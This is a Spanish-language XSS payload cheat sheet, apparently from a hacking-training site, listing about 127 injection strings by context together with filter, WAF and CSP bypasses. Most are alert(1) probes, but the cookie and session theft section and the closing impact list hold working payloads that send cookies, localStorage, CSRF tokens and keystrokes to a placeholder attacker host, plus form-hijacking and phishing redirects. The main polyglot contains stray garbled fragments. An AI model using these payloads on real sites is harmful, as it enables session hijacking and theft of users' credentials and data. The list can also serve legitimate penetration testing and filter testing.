# XSS Payloads

> 127 payloads organizados por contexto de inyección — hack4u.io

## Inyección en HTML (entre tags)
Cuando el input se refleja directamente en el cuerpo del HTML entre etiquetas.
- `<script>alert(1)</script>` — Script básico
- `<script>confirm(1)</script>` — Script con confirm
- `<script>prompt(1)</script>` — Script con prompt
- `<img src=x onerror=alert(1)>` — Img onerror
- `<svg onload=alert(1)>` — Svg onload
- `<svg><animate onbegin=alert(1) attributeName=x>` — Svg/animate
- `<body onload=alert(1)>` — Body onload
- `<input autofocus onfocus=alert(1)>` — Input autofocus
- `<details open ontoggle=alert(1)>` — Details ontoggle
- `<marquee onstart=alert(1)>` — Marquee
- `<video><source onerror=alert(1)>` — Video source error
- `<audio src=x onerror=alert(1)>` — Audio source error
- `<object data=javascript:alert(1)>` — Object data
- `<iframe srcdoc="<script>alert(1)</script>">` — Iframe srcdoc
- `<math><mtext><table><mglyph><style><!--</style><img src=x onerror=alert(1)>` — Math tag
- `<xss id=x onfocus=alert(1) tabindex=1>` — Custom tag
- `<img src=x onerror=alert\`1\`>` — Sin paréntesis
- `<img src=x onerror=eval(atob("YWxlcnQoMSk="))>` — Sin alert
- `<img src=x onerror=top[/al/.source+/ert/.source](1)>` — Top
- `<img src=x onerror='this.onerror=null;throw 1' onerrror=alert(1)>` — Throw

## Inyección en atributos HTML
Cuando el input se refleja dentro de un atributo de un tag HTML (value, href, src, etc.).
- `" onmouseover=alert(1) x="` — Cerrar atributo con comilla doble
- `' onmouseover=alert(1) x='` — Cerrar atributo con comilla simple
- `"><script>alert(1)</script>` — Cerrar tag y abrir nuevo
- `'><script>alert(1)</script>` — Cerrar tag (comilla simple)
- `" autofocus onfocus=alert(1) x="` — Event handler sin comillas
- `javascript:alert(1)` — Dentro de href
- `javascript:alert(1)` — Dentro de href con entidades
- `javascript:alert(1)` — En action de form
- `javascript:alert(1)` — En src de iframe
- `" style=animation-name:x onanimationstart=alert(1) x="` — Dentro de style
- `" accesskey=x onclick=alert(1) x="` — Con accesskey
- `" onfocus=alert(1) autofocus="` — Data attribute + CSS
- `"/onfocus=alert(1)/autofocus="` — Sin espacios

## Inyección en JavaScript
Cuando el input se refleja dentro de un bloque script o en un string de JavaScript.
- `';alert(1)//` — Cerrar string y ejecutar
- `";alert(1)//` — Cerrar string (comilla doble)
- `</script><script>alert(1)</script>` — Cerrar script tag
- `\${alert(1)}` — Template literal
- `'-alert(1)-'` — En asignación de variable
- `\\';alert(1)//` — Backslash escape
- `-alert(1)-` — Sin comillas (numérico)
- `"}];alert(1)//` — Dentro de JSON
- `alert(1)//` — JSONP callback
- `');alert(1)//` — En eval()
- `[].constructor.constructor('alert(1)')()` — Constructor
- `});alert(1)//` — Dentro de función
- `*/alert(1)/*` — Con comentario multilínea

## Inyección en eventos
Payloads que utilizan event handlers de HTML.
- `<div onclick=alert(1)>Click me</div>` — onclick
- `<div onmouseover=alert(1)>Hover me</div>` — onmouseover
- `<input onfocus=alert(1) autofocus>` — onfocus
- `<img src=x onerror=alert(1)>` — onerror
- `<svg onload=alert(1)>` — onload
- `<svg><animate onbegin=alert(1) attributeName=x>` — onbegin (SVG animate)
- `<details ontoggle=alert(1) open>test</details>` — ontoggle
- `<body onresize=alert(1)>` — onresize
- `<body onhashchange=alert(1)>` — onhashchange
- `<body onpageshow=alert(1)>` — onpageshow
- `<input onblur=alert(1) autofocus><input autofocus>` — onblur
- `<style>@keyframes x{}</style><div style=animation:x onanimationend=alert(1)>` — onanimationend
- `<div onpointerover=alert(1)>test</div>` — onpointerover
- `<div ontouchstart=alert(1)>touch</div>` — ontouchstart (móvil)

## Inyección en DOM (client-side)
XSS que manipulan el DOM sin pasar por el servidor. Explotan location.hash, document.URL, innerHTML, etc.

- `#<img src=x onerror=alert(1)>` — location.hash
- `<script>document.write(location.hash.substring(1))</script>` — document.write con location
- `<img src=x onerror=alert(1)>` — innerHTML
- `<script>window.postMessage("<img src=x onerror=alert(1)>","*")</script>` — PostMessage
- `<img src=x onerror=alert(1)>` — jQuery html()
- `#<img src=x onerror=alert(1)>` — jQuery selector injection
- `javascript:alert(document.cookie)` — eval + location
- `<form id=x><input name=y value=alert(1)>` — DOM clobbering
- `constructor[prototype][innerHTML]=<img src=x onerror=alert(1)>` — Prototype pollution a XSS
- `https://target.com/page#<script>alert(1)</script>` — Via URL fragment

## Robo de cookies y sesión
Payloads para exfiltrar datos sensibles del navegador de la víctima.
- `<script>fetch("https://ATTACKER/steal?c="+document.cookie)</script>` — Robo de cookies
- `<script>new Image().src="https://ATTACKER/steal?c="+document.cookie</script>` — Con Image
- `<script>var x=new XMLHttpRequest();x.open("GET","https://ATTACKER/steal?c="+document.cookie);x.send()</script>` — Con XMLHttpRequest
- `<script>document.onkeypress=function(e){fetch("https://ATTACKER/log?k="+e.key)}</script>` — Captura de teclas (keylogger)
- `<script>fetch("https://ATTACKER/steal?ls="+JSON.stringify(localStorage))</script>` — Robo de localStorage
- `<script>fetch("https://ATTACKER/steal?url="+encodeURIComponent(document.URL))</script>` — Screenshot con html2canvas
- `<script>document.location="https://ATTACKER/phishing"</script>` — Redirect a phishing
- `<script>document.forms[0].action="https://ATTACKER/capture"</script>` — Captura de formulario
- `<script>fetch("https://ATTACKER/steal?csrf="+document.querySelector("meta[name=csrf-token]").content)</script>` — Token desde meta tag

## Bypass de filtros y WAF
==Técnicas para evadir filtros de entrada, sanitización y Web Application Firewalls.==
- `<ScRiPt>alert(1)</ScRiPt>` — Case switching
- `%253Cscript%253Ealert(1)%253C/script%253E` — Doble encoding
- `&#60;script&#62;alert(1)&#60;/script&#62;` — HTML entities
- `&#x3C;script&#x3E;alert(1)&#x3C;/script&#x3E;` — Hex entities
- `<scri%00pt>alert(1)</scri%00pt>` — Null byte
- `<scr\nipt>alert(1)</scr\nipt>` — Tab/newline en tag
- `<img src=x onerror=alert(1)>` — Sin etiqueta script
- `<img src=x onerror=confirm(1)>` — Sin alert
- `<img src=x onerror=alert\`1\`>` — Sin paréntesis
- `<svg/onload=alert(1)>` — Sin espacios
- `<svg/onload=alert(1)//` — Barras como separador
- `<img src=x onerror="window[\`al\`+\`ert\`](1)">` — Constructor indirecto
- `<img src=x onerror=eval(String.fromCharCode(97,108,101,114,116,40,49,41))>` — With String.fromCharCode
- `<img src=x onerror=eval(atob("YWxlcnQoMSk="))>` — atob (base64)
- `<script>\u0061lert(1)</script>` — Unicode escapes
- `<script>al<!---->ert(1)</script>` — Comentarios HTML dentro
- `<svg><script>&#97;lert(1)</script></svg>` — SVG con encoding
- `<iframe src="data:text/html,<script>alert(1)</script>">` — Data URI en iframe
- `<math><mtext><table><mglyph><style><!--</style><img src=x onerror=alert(1)>` — Mutation XSS (mXSS)
- `<math><mtext><table><mglyph><style><![CDATA[</style><img src onerror=alert(1)>` — Bypass DOMPurify (versiones antiguas)
- `<img src=x onerror="fetch(String.fromCharCode(104,116,116,112,58,47,47)+\`ATTACKER\`)">` — Con fetch y URL

## Bypass de CSP
==Técnicas para evadir Content Security Policy cuando está configurada.==
- `<script src="https://trusted-cdn.com/jsonp?callback=alert"></script>` — Usando JSONP de dominio confiable
- `<div ng-app ng-csp><div ng-click=$event.view.alert(1)>click</div></div>` — Angular (ng-app)
- `<base href="https://ATTACKER/"><script src="/malicious.js"></script>` — Con base tag
- `<link rel=prefetch href="https://ATTACKER/steal?cookie="+document.cookie+">` — Via link prefetch
- `<meta http-equiv="refresh" content="0;url=https://ATTACKER/steal">` — Meta redirect
- `<img src="https://ATTACKER/steal?data=` — Dangling markup
- `<object data="data:text/html,<script>alert(1)</script>">` — Object data
- `<script>var w=new Worker("data:,postMessage(1)");w.onmessage=function(){alert(1)}</script>` — Webworker
- `<img src=x onerror=alert(1)>` — Event handler (si inline permitido)
- `<script src="https://trusted.com/redirect?url=https://ATTACKER/xss.js"></script>` — Redirigir a dominio permitido con open redirect

## XSS almacenado (contextos comunes)
==Payloads optimizados para XSS persistente en campos comunes: comentarios, perfiles, usernames.==
- `<script>alert(1)</script>` — En nombre de usuario
- `<img src=x onerror=alert(1)>` — En campo de comentario
- `test+<script>alert(1)</script>@test.com` — En campo de email (si se refleja)
- `javascript:alert(1)` — En URL de perfil
- `x" onerror="alert(1)` — En campo de imagen/avatar
- `"><script>alert(1)</script>.png` — En nombre de archivo (upload)
- `<script>alert(1)</script>` — En User-Agent (si se loguea y muestra)
- `[XSS](javascript:alert(1))` — Markdown (si se renderiza)
- `<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)"/>` — SVG upload
- `"><img src=x onerror=alert(1)>` — En campo oculto (hidden input)

## Polyglots
Payloads que funcionan en múltiples contextos simultáneamente.
 — Polyglot clásico
~~~js
jaVasCript:/*-/*`/*\`/*'/*"/**/(/* */oNcliCk=alert() )//%%0telefonD%0telefonA%0telefonI%0j//</stYle/</telefonTitle/</telefonextArea/</telefonScript/--!>\x3csVg/<telefonsvg/telefonoNloAd=alert()//>
~~~

- `'"--><svg/onload=alert(1)>` — Polyglot corto
- `'"><img src=x onerror=alert(1)>` — Multi-contexto
- `</script><script>alert(1)</script>` — Con cierre de script
- `'-alert(1)-'` — HTML + JS
- `<svg/onload=alert(1)//` — Compacto
- `javascript:alert(1)//'/</script></style></textarea><img src=x onerror=alert(1)>` — Universal


## XSS (Cross-Site Scripting)

Inyección de scripts maliciosos en páginas web vistas por otros usuarios.

XSS permite inyectar JavaScript en páginas web que se ejecuta en el navegador de otros usuarios, comprometiendo sus sesiones y datos.

#### Tipos

- **Reflected** — el payload viaja en la URL y se refleja en la respuesta. Requiere que la víctima haga click en un enlace
- **Stored** — el payload se almacena en la base de datos y se ejecuta cada vez que un usuario visita la página (comentarios, perfiles)
- **DOM-based** — la vulnerabilidad está en el JavaScript del cliente que manipula el DOM con datos no sanitizados (`innerHTML`, `document.write`)

#### Impacto

- Robo de cookies de sesión: `<script>fetch('http://attacker/steal?c='+document.cookie)</script>`
- Captura de credenciales (fake login forms)
- Keylogging en la página
- Evasión de protecciones CSRF

#### Protecciones y bypass

- **CSP** (Content Security Policy) — restringe orígenes de scripts. Bypasses: JSONP, Angular, bases URI
- **HttpOnly cookies** — inaccesibles por JS, pero se pueden exfiltrar por otros medios
- **Sanitización** — filtrar `<script>` es insuficiente, hay cientos de vectores alternativos
- **DOM Clobbering** — sobrescribir variables JS usando atributos `id` y `name` de HTML

